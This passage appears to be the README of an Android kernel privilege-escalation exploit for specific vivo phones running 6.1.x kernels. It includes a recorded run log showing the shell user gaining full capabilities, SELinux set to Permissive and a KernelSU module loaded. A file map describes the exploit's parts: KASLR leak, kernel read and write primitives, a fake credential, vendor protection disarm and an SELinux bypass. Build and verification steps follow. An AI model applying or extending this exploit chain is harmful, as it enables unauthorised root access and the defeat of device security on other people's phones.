- **Device profile**: V2352GA / PD2352, kernel
  `6.1.145-android14-11-maybe-dirty`, 8 CPUs, entered as uid 2000
  `u:r:shell:s0`; the KASLR slide changes on every boot. The 6.1.145 profile
  layout is the same on V2352A.

### Recorded full-chain excerpt (earlier 11-write build, run 3)

This excerpt is from the earlier field-store build (kept as device history); the
current optimized build swaps a 2-write fake cred and logs the fast-reader
lines instead.

```text
[hist] prep h2w1: pinned cpu=6
[hist] prep h2w1: capture helpers=8 qhi=384 qlo=222 parent_pairs=4
[hist] prep h2w1: capture hit polls=1 topup=512
[+] prep h2w1: slot verified (capture frozen, topup=512)
[+] write arm: readback=0x217a400000000000 verified
...
[hist] prep h2w3: capture hit polls=5 topup=512
[+] prep h2w3: slot verified (capture frozen, topup=512)
...
[+] write selinux: readback=0x10101010000 verified
[ksu] start uid=0 selinux=Permissive
CapInh:	0000000000000000
CapPrm:	000001ffffffffff
CapEff:	000001ffffffffff
CapBnd:	000001ffffffffff
CapAmb:	0000000000000000
Seccomp:	0
[ksu] late-load rc=0
[ksu] module live
[ksu] debug_version=Kernel Version: 35136
[ksu] modules_final=1
[ksu] enforce=Enforcing
```

## 5. File map

| File | Role |
|---|---|
| `histogram.h` | shared header, tracefs paths, `CAPFULL`, synthetic/payload/capture/cred constants, shared-cache struct, KASLR limits, verify modes, child report protocol, prototypes |
| `target-6.1.{57,124,145}.h` | generated: 9 symbols, cred/task call-site return addresses, task allocation bounds, 55 BTF offsets, `.data..__bss_stop` bounds |
| `gen_targets.py` | regenerates target headers from `_kernel_6.1.*.bin` + kallsyms + disassembly (capstone) + `references/.../vmlinux.btf` |
| `main.c` | `probe`/`leak`/`write`/`run`/`build`/`wait`, `wait_main`, completion setup, shared-cache init, `kfast` enable/cleanup, `--cpu`/`--quiet` |
| `trace.c` | trace enable/disable/reset, ring grow/restore, rss_stat kick, raw trace parser, `leak_slide`, `hbv` reader/parser, persistent drain fds, `kread_batch`/`kread64`/`kread_bytes`/`kread_str`/`kread_many64`, `kfast` kprobe reader, `pfast` capture poller, cleanup |
| `cve.c` | shared cache, payload builder (optional fake cred at 0x400), `named_h1` (newest-first)/`find_fpower` (cached)/`find_h3`, `verify_slot`, hold-and-capture helpers + top-up + `pin_write_cpu`, `do_prep`/`do_fire`, `write8_common`/`hist_write8`/`hist_write8_fakecred` fork+park, `cve_leftover_check`, `cve_prepare`, `hist_arm_oktf` |
| `cred.c` | kmem scanners `scan_cred`/`scan_task`, `spawn_wait_child`, `discover_cred`, `read_cred_refs`, 2-write `install_fake_cred` |
| `vr.c` | `vr_disarm` (3 zero writes), `safemode_disable` |
| `selinux.c` | `selinux_window_store` (clear enforcing low byte) |
| `ksu.c` | `/data/local/tmp/ksu_stage.sh` writer, `ksud late-load` runner, cleanup |
| `util.c` | millisecond-timestamped logging, completion byte, file/number/endian helpers |
| `verify_histogram.py` | host verification: targets vs Image + BTF, payload layout, source ordering/safety invariants, binaries and app assets |
| `build.cmd` | NDK 29 build for all 3 profiles + publish into app assets |
| `.gitignore` | ignores binaries, `target.h`, `*.o`, `*.pyc`, `__pycache__` |
| `LICENSE`, `NOTICE` | GPL-2.0-only license and attribution |

## 6. Host verification

```text
python gen_targets.py        -> 3 target-*.h headers
build.cmd                    -> BUILD_OK (histogram, histogram-6.1.124, histogram-6.1.57)
python verify_histogram.py   -> HISTOGRAM_VERIFY=PASS
```

`verify_histogram.py` needs neither the compiler nor the device. It checks:
target headers against the release Image kallsyms, call-site disassembly and
`vmlinux.btf` for all three profiles (9 symbols + 55 BTF offsets + sites +
bounds, cred size 0xB0, `hist_trigger_data` 0x7E8, `field_var_hist` 16 B);
payload layout and offsets against BTF; fake-cred placement and 2-write
install; source ordering and safety invariants (first write arm, forked child
parks after readback, no trigger-file read after fire, hold-and-capture
ordering, `pfast` setup/cleanup ordering and fallback, `kfast` fallback,
vr/cred/SELinux/wake order, one-run gate, ksud checks); and that the three
binaries are aarch64 ELF64 and match the published app assets.

App:

```text
gradlew.bat :app:testDebugUnitTest :app:assembleRelease --offline --no-configuration-cache
-> BUILD SUCCESSFUL
```

## License and credits

GPL-2.0-only; see `LICENSE` and `NOTICE`. This tree is the 6.1.x native
backend port of the CVE-2026-99235 exploit engine
(`CVE-2026-99235-vivo-5.15.197` / ExtractKit, MPL-2.0, by Aoki-Shinshi,
FatBrother1, wmdhs12138 and contributors). The worker flow, kmem discovery,
`vr.ko` disarm, SELinux window, safemode and ksud late-load script follow
`wacom-native` (GPL-2.0-only, Copyright (C) 2026 Yunnijian) and
`timer-native` (MIT), included under GPL-2.0-only with the original author's
permission. The generated `target-6.1.*.h` files are only valid for the exact
V2352A / V2352GA kernel images they were generated from. Intended for testing
on devices you own or are authorised to access only.
